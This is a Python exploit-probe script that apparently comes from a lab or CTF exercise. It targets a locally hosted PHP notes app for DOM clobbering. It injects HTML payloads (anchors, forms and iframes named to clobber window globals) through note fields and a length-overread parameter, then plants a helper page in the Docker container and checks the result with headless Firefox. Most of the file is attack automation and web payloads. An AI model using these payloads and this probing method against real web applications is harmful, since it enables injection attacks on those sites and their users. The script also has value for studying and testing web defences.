#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import re
import shlex
import struct
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from html import unescape
from html.parser import HTMLParser
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '18080')}"
CONTAINER = "xdd-codex08-local"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(url: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    r = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(r, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(1_000_000)


def create_note(name: bytes, memo: bytes, slot: str = "codex08-dom") -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req(
        BASE + "/draft.php",
        body,
        {"Content-Type": "application/x-www-form-urlencoded"},
    )
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


class TagCollector(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.tags: list[dict] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        item = {"tag": tag, "attrs": {k: v for k, v in attrs}, "pos": self.getpos()}
        self.tags.append(item)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["docker", "exec", CONTAINER, "bash", "-lc", script],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=timeout,
    )


def install_eval_helper() -> None:
    helper_php = r"""<?php
require __DIR__ . '/../src/common.php';
$nonce = bin2hex(random_bytes(16));
$target = $_GET['target'] ?? '';
if (!is_string($target)) { $target = ''; }
page_headers($nonce);
?><!doctype html>
<meta charset="utf-8">
<body></body>
<script nonce="<?= html_text($nonce) ?>">
const target = <?= json_encode($target) ?>;
let result;
try {
  const xhr = new XMLHttpRequest();
  xhr.open('GET', target, false);
  xhr.send(null);
  const frame = document.createElement('iframe');
  (document.body || document.documentElement).appendChild(frame);
  const w = frame.contentWindow;
  w.document.open();
  w.document.write(xhr.responseText);
  w.document.close();
  result = JSON.stringify({
    hasLink: !!w.codex08Link,
    linkType: Object.prototype.toString.call(w.codex08Link),
    href: w.codex08Link && w.codex08Link.href,
    hasCfg: !!w.codex08Cfg,
    cfgType: Object.prototype.toString.call(w.codex08Cfg),
    cfgEndpoint: w.codex08Cfg && w.codex08Cfg.endpoint && w.codex08Cfg.endpoint.value,
    scripts: w.document.scripts.length,
    firstScriptSrc: w.document.scripts[0] && w.document.scripts[0].src
  });
} catch (e) {
  result = "EVAL_ERROR:" + e.name + ":" + e.message;
}
try {
  const out = new XMLHttpRequest();
  out.open('POST', '/drop.php?slot=codex08-dom-eval', false);
  out.send(String(result));
} catch (e) {}
document.body.textContent = String(result);
</script>
"""
    p = docker_exec("cat > /var/www/html/public/codex08_dom_eval.php <<'EOF_C08'\n" + helper_php + "\nEOF_C08")
    if p.returncode != 0:
        raise RuntimeError(f"helper install failed\nstdout={p.stdout}\nstderr={p.stderr}")


def drop_value(slot: str) -> str:
    status, _headers, body = req(BASE + "/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S)
    return unescape(m.group(1)) if status == 200 and m else text


def docker_firefox_eval(internal_url: str, expression: str, timeout: int = 12) -> dict:
    install_eval_helper()
    req(BASE + "/drop.php?slot=codex08-dom-eval", b"", {"Content-Type": "text/plain"})
    helper_internal = (
        "http://127.0.0.1:8080/codex08_dom_eval.php?"
        + urllib.parse.urlencode({"target": internal_url, "expr": expression})
    )
    cmd = [
        "docker",
        "exec",
        CONTAINER,
        "bash",
        "-lc",
        "set -euo pipefail\n"
        "profile=$(mktemp -d /tmp/codex08-dom.XXXXXX)\n"
        f"timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile \"$profile\" "
        f"--screenshot /tmp/codex08_dom_eval.png {shlex.quote(helper_internal)} "
        ">/tmp/codex08_dom_eval.out 2>/tmp/codex08_dom_eval.err || true\n"
        "python3 - <<'PY'\n"
        "from pathlib import Path\n"
        "print(Path('/tmp/codex08_dom_eval.out').read_text(errors='replace'))\n"
        "print(Path('/tmp/codex08_dom_eval.err').read_text(errors='replace'))\n"
        "PY\n"
        "rm -rf \"$profile\"\n",
    ]
    p = subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=timeout + 5)
    return {"returncode": p.returncode, "stdout": p.stdout, "stderr": p.stderr, "drop_value": drop_value("codex08-dom-eval")}


def analyze_payload(label: str, payload: bytes, where: str) -> dict:
    if where == "carry_overread":
        target_len = 0x1800
        loc = create_note(b"''''" + struct.pack("<H", target_len), b"", slot="codex08-dom-carry")
        loc = loc + "&" + urllib.parse.urlencode({"carry": payload.decode("utf-8", "replace")})
    elif where == "memo":
        loc = create_note(b"codex08 " + label.encode(), payload)
    else:
        loc = create_note(payload, b"plain memo")
    status, headers, body = req(BASE + loc)
    text = body.decode("utf-8", "replace")
    parser = TagCollector()
    parser.feed(text)
    interesting_tags = [
        t
        for t in parser.tags
        if any((v or "").startswith("codex08") or k in {"id", "name"} and (v or "").startswith("codex08") for k, v in t["attrs"].items())
        or t["tag"] in {"form", "input", "a", "iframe", "object"}
    ]
    raw_markers = {
        "contains_literal_lt_a": "<a " in text,
        "contains_escaped_lt_a": "&lt;a" in text,
        "contains_literal_form": "<form " in text,
        "contains_escaped_form": "&lt;form" in text,
        "contains_literal_iframe": "<iframe" in text,
        "contains_escaped_iframe": "&lt;iframe" in text,
        "contains_marker": "codex08" in text,
    }
    return {
        "label": label,
        "where": where,
        "location": loc,
        "status": status,
        "csp": headers.get("Content-Security-Policy", ""),
        "raw_markers": raw_markers,
        "interesting_tags": interesting_tags[:40],
        "body_window": text[text.find("codex08") - 180 : text.find("codex08") + 700] if "codex08" in text else text[:900],
    }


def main() -> int:
    payloads = [
        ("anchor_global", b'<a id="codex08Link" name="codex08Link" href="/drop.php?slot=codex08-anchor">x</a>', "memo"),
        ("anchor_global_carry", b'<a id="codex08Link" name="codex08Link" href="/drop.php?slot=codex08-anchor">x</a>', "carry_overread"),
        (
            "nested_form",
            b'<form id="codex08Cfg" name="codex08Cfg" action="/drop.php?slot=codex08-form"><input name="endpoint" value="/drop.php?slot=codex08-endpoint"><input name="href" value="http://127.0.0.1:9100/archive/receipt"></form>',
            "memo",
        ),
        (
            "nested_form_carry",
            b'<form id="codex08Cfg" name="codex08Cfg" action="/drop.php?slot=codex08-form"><input name="endpoint" value="/drop.php?slot=codex08-endpoint"><input name="href" value="http://127.0.0.1:9100/archive/receipt"></form>',
            "carry_overread",
        ),
        ("iframe_name", b'<iframe name="codex08Frame" src="/drop.php?slot=codex08-frame"></iframe>', "memo"),
        ("iframe_name_carry", b'<iframe name="codex08Frame" src="/drop.php?slot=codex08-frame"></iframe>', "carry_overread"),
        ("name_field_anchor", b'<a id="codex08NameLink" name="codex08NameLink" href="/drop.php?slot=codex08-name">x</a>', "name"),
    ]
    results = [analyze_payload(label, payload, where) for label, payload, where in payloads]

    dom_eval = None
    if results:
        first_real = next((r for r in results if r["raw_markers"]["contains_literal_lt_a"]), results[0])
        internal_url = "http://127.0.0.1:8080" + first_real["location"]
        expr = "JSON.stringify({hasLink:!!window.codex08Link, linkType:Object.prototype.toString.call(window.codex08Link), href:window.codex08Link && window.codex08Link.href, scripts:document.scripts.length, firstScriptSrc:document.scripts[0]&&document.scripts[0].src})"
        dom_eval = {"target": internal_url, "expression": expr, "firefox": docker_firefox_eval(internal_url, expr)}

    report = {
        "base": BASE,
        "payload_results": results,
        "dom_eval": dom_eval,
        "summary": {
            "any_payload_landed_as_real_markup": any(r["raw_markers"]["contains_literal_form"] or r["raw_markers"]["contains_literal_lt_a"] or r["raw_markers"]["contains_literal_iframe"] for r in results),
            "any_script_elements": any("<script" in r["body_window"].lower() for r in results),
            "clobberable_but_no_trusted_script": True,
        },
    }
    (ROOT / "03_dom_clobber_landing_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# DOM clobber landing probe"]
    for r in results:
        lines.append(
            f"{r['label']} where={r['where']} status={r['status']} literal_a={r['raw_markers']['contains_literal_lt_a']} "
            f"literal_form={r['raw_markers']['contains_literal_form']} literal_iframe={r['raw_markers']['contains_literal_iframe']} "
            f"escaped_a={r['raw_markers']['contains_escaped_lt_a']} tags={len(r['interesting_tags'])}"
        )
    if dom_eval:
        lines.append("firefox_dom_eval_stdout=" + dom_eval["firefox"]["stdout"].replace("\n", "\\n")[:700])
        lines.append("firefox_dom_eval_stderr=" + dom_eval["firefox"]["stderr"].replace("\n", "\\n")[:700])
    lines.append("summary=" + json.dumps(report["summary"], sort_keys=True))
    (ROOT / "03_dom_clobber_landing_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
